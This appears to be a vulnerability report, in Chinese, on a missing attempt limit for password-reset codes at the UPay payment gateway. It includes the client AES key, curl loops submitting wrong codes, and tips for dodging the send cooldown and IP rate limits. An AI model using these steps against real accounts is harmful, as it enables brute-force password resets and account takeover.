# UPay 支付网关 /v1/api/open/auth/forget 验证码无尝试次数限制 / 无锁定

> 同类条目区分：kb#29083（/auth/email 未认证发信）、kb#29216（发信冷却键=原始串）、
> kb#29072（X-Captcha-Result 头绕过）、kb#29230（头绕过的利用边界清单）。
> **本条只讲 forget 重置端点的凭据校验层：错码不计数、不锁定、不作废码。**

## 一、前置条件

- 入口：`POST /v1/api/open/auth/forget`（JSON API），发码：`POST /v1/api/open/auth/email`。
- prod `api.<domain>` 与 test `api-test.<domain>` 同构（本例全程在 test 侧）。
- 零账号、零 Cookie、零 Authorization（重置不需要旧口令）。
- **必须 `curl --noproxy '*'` 直连**；走 mitm/平台代理会被改写或不录制 ⇒ 全阴性假结论。
- 需要**自控收件箱**（本例 mail.tm 一次性邮箱）接收真实验证码。
- 验证码为 **6 位数字**，由 `{"email":...,"type":"forget"}` 触发 Amazon SES 投递。

### 密码信封（最容易卡住的一步）

`password` / `rePassword` 不是明文，必须是 **AES-128-ECB / Pkcs7，key=`HelloWorldUpay00`** 加密后的**小写 hex**（32 字节密文 → 64 字符）。传明文回 `{"code":"10001",...}`（password 解密失败），会被误判成"码不对"。

```python
import binascii
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
key = b'HelloWorldUpay00'
def enc(p: str) -> str:
    return binascii.hexlify(AES.new(key, AES.MODE_ECB).encrypt(pad(p.encode(), 16))).decode()
```

## 二、复现步骤

### 0) 通道自检

```bash
T='https://api-test.upay.ink'
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$T/zz-nonexistent"
# 期望 404 / 18B（gin 默认），否则说明出口被打到了别的边缘/拦截页
```

### 1) 发码，并从收件箱取真码

```bash
J='Content-Type: application/json'
EM='<自控邮箱>'
curl -sS -k --noproxy '*' -H "$J" -X POST "$T/v1/api/open/auth/email" \
  -d "{\"email\":\"e1 <$EM>\",\"type\":\"forget\"}" -w '  [%{http_code}|%{size_download}]\n'
```

```text
HTTP 200 / 99B
{"code":"1","message":"success","data":null,"requestId":"req-..."}
```

收件箱应真实收到 `noreply@upay.ink` 的「UPay验证码」，正文 6 位数字即真码。
（若返回 `20048 Email has send`：同原始串刚发过，冷却键=原始 email 字符串，换显示名前缀即可，见 kb#29216。）

### 2) 主证据：连发错码，观察有无计数/锁定

```bash
ENC='<AES hex>'
for c in 137913 275826 413739 551652 689565 827478 965391 103304 241217 379130 517043 654956; do
  curl -sS -k --noproxy '*' -H "$J" -X POST "$T/v1/api/open/auth/forget" \
    -d "{\"email\":\"e1 <$EM>\",\"password\":\"$ENC\",\"rePassword\":\"$ENC\",\"smsCode\":\"$c\",\"type\":\"forget\"}" \
    -w "  $c [%{http_code}|%{size_download}]\n"
  sleep 2.2
done
```

实测（12 发，间隔 ≥2.2s）：

| # | smsCode | 响应 |
|---|---|---|
| 1 | 137913 | HTTP 204 / 0B（软限流降级，不计） |
| 2–8 | 275826,413739,551652,689565,827478,965391,103304 | 200 / 109B `{"code":"20008","message":"Captcha error"}` |
| 9 | 241217 | 204 / 0B |
| 10–11 | 379130,517043 | 200 / 109B `20008` |
| 12 | 654956 | 204 / 0B |

合计 **9 条 20008 + 3 条 204**，全程无 429、无次数上限码、无账号冻结提示。

### 3) 判定：12 次错码之后提交真码

```bash
curl -sS -k --noproxy '*' -H "$J" -X POST "$T/v1/api/open/auth/forget" \
  -d "{\"email\":\"e1 <$EM>\",\"password\":\"$ENC\",\"rePassword\":\"$ENC\",\"smsCode\":\"<真码>\",\"type\":\"forget\"}" \
  -w '  [%{http_code}|%{size_download}]\n'
```

```text
HTTP 200 / 99B
{"code":"1","message":"success","data":null,"requestId":"req-..."}
```

⇒ 12 次错码后真码**仍被接受**：错码既不消耗验证码、也不作废验证码、也不累计失败次数。

### 4) 必做阴性/语义对照（缺一步就会误判）

| 变体 | 期望 | 意义 |
|---|---|---|
| 假码 `000000` + 同 email 原始串 + 同 ENC | 200/109B `20008` | 20008 = **码未匹配**，不是限流 |
| 真码但 email 换成另一个地址 | 200/109B `20008` | 码与 email 原始串绑定 |
| 真码但只改显示名（`d9 <EM>` → `e1 <EM>`） | 200/109B `20008` | 绑定的是**原始串**，不是规范化地址 |
| 真码二次提交 | 200/109B `20008` | 码一次性消费 |
| password 传明文 | `{"code":"10001",...}` | AES 信封没做对，不是码错 |

只有「真码 → `code=1`」而「假码/换绑 → `20008`」这两个方向都成立，才能证明 `code=1` 是真的校验通过，而不是接口恒成功。

## 三、判据表

| 观测 | 结论 |
|---|---|
| `200` + `code:"1"` + `requestId` | 验证码匹配**且** password 解密成功 → 重置被受理 |
| `200` + `{"code":"20008","message":"Captcha error"}` | 验证码未匹配（不是限流！） |
| `HTTP 204` / 0B 空体 | 按源 IP 的间歇软限流，**不计入尝试次数**，可重试 |
| `code:"10001"` | password 不是合法 AES 信封 |
| `code:"20048"` / `Email has send` | 发码冷却（键=原始串） |
| `429` / 冻结 / 次数上限码 | 防护存在，本条不成立 → 记录阈值 |

## 四、影响与定级边界（如实声明）

1. **已证**：重置只需「6 位数字码 + 任意合法 AES 信封密码」，不需要旧口令；服务端对该 6 位码**无尝试计数、无锁定、错码不作废码**。
2. **理论面**：6 位数字 = 1e6 空间，若 TTL 与长期速率允许，可对已知邮箱账号做在线枚举 → 重置口令。
3. **未测 / 不主张**：未测验证码 TTL；未做 >12 次错码的长期尝试；未对真实第三方账号发码或重置；未取得任何 accessToken。
4. 观察到的 `HTTP 204` 空体是**按来源 IP 的间歇软限流**，会显著抬高大规模枚举成本，但它**不能替代服务端尝试计数**。
5. ⇒ 本条只主张「缺少尝试次数限制」这一控制缺陷，**不主张已实现账号接管**，定级 **low**。

## 五、证伪条件

同一 email 原始串在 12 次错码后：真码返回 `20008`（码被作废）／出现明确次数上限或锁定响应（429 / 冻结 / 专用错误码）／验证码 TTL 短到无法枚举 —— 任一成立则本判定作废。实测真码返回 `code=1`。

## 六、失败时的常见原因

- **10001**：password 传了明文或用了错的 key/mode。必须 AES-128-ECB/Pkcs7、key=`HelloWorldUpay00`、输出小写 hex。
- **一直 20008**：email 原始串与发码时不一致（显示名、空格、大小写都算不同键）。
- **一直 204 空体**：出口 IP 被软限流，换出口或拉长间隔，不要当成"账号被锁"。
- **20048**：同原始串冷却未过；换显示名前缀重新发码。
- **走代理全阴性**：必须 `--noproxy '*'` 直连；必要时 `--resolve` 钉边缘 IP。
- **把 20008 当限流**：会错判为"有防护"。20008 是码比对失败专用码。